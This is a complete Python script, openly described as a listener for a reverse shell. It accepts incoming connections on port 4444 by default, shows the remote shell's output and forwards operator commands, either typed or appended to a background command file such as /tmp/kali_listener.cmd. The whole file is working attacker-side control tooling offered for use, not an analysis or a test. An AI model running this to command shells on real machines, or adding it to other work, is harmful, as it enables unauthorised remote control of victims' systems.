#!/usr/bin/env python3
"""Interactive listener for the reverse shell.

Accepts one client at a time and relays it to this process's stdin/stdout.
Commands can alternatively be appended to a command file (default
/tmp/kali_listener.cmd) — each appended newline-terminated line is sent to
the connected client. Use the command file when the listener runs in the
background with no terminal attached.

Usage:
    listener.py [PORT [CMDFILE]]
"""
import os
import socket
import sys
import threading
import time

POLL_INTERVAL = 0.2


def writable() -> bool:
    return sys.stdout is not None and not sys.stdout.closed


def log(msg: str) -> None:
    if writable():
        print(msg, flush=True)


def relay(conn: socket.socket, cmdfile: str) -> None:
    stop = threading.Event()

    def socket_to_stdout() -> None:
        try:
            while True:
                data = conn.recv(4096)
                if not data:
                    break
                if writable():
                    sys.stdout.buffer.write(data)
                    sys.stdout.buffer.flush()
        except OSError:
            pass
        stop.set()

    def cmdfile_to_socket() -> None:
        offset = 0
        try:
            offset = os.path.getsize(cmdfile) if os.path.exists(cmdfile) else 0
        except OSError:
            offset = 0
        while not stop.is_set():
            try:
                size = os.path.getsize(cmdfile)
                if size < offset:
                    offset = 0  # file was truncated/replaced
                if size > offset:
                    with open(cmdfile, "rb") as f:
                        f.seek(offset)
                        data = f.read()
                        offset = f.tell()
                    if data:
                        conn.sendall(data)
            except OSError:
                break
            time.sleep(POLL_INTERVAL)

    up = threading.Thread(target=socket_to_stdout, daemon=True)
    poll = threading.Thread(target=cmdfile_to_socket, daemon=True)
    up.start()
    poll.start()
    up.join()
    stop.set()
    poll.join(timeout=1.0)
    log("\n[client disconnected]")


def main(argv: list[str]) -> int:
    try:
        port = int(argv[1]) if len(argv) > 1 else 4444
    except ValueError:
        print("port must be an integer", file=sys.stderr)
        return 2
    if not 0 < port < 65536:
        print("port out of range", file=sys.stderr)
        return 2
    cmdfile = argv[2] if len(argv) > 2 else "/tmp/kali_listener.cmd"

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", port))
    srv.listen(4)
    log(f"listening on 0.0.0.0:{port} (cmd file: {cmdfile})")

    while True:
        conn, addr = srv.accept()
        log(f"[+] connection from {addr[0]}:{addr[1]}")
        try:
            relay(conn, cmdfile)
        except OSError as exc:
            log(f"[!] relay error: {exc}")
        finally:
            try:
                conn.close()
            except OSError:
                pass


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
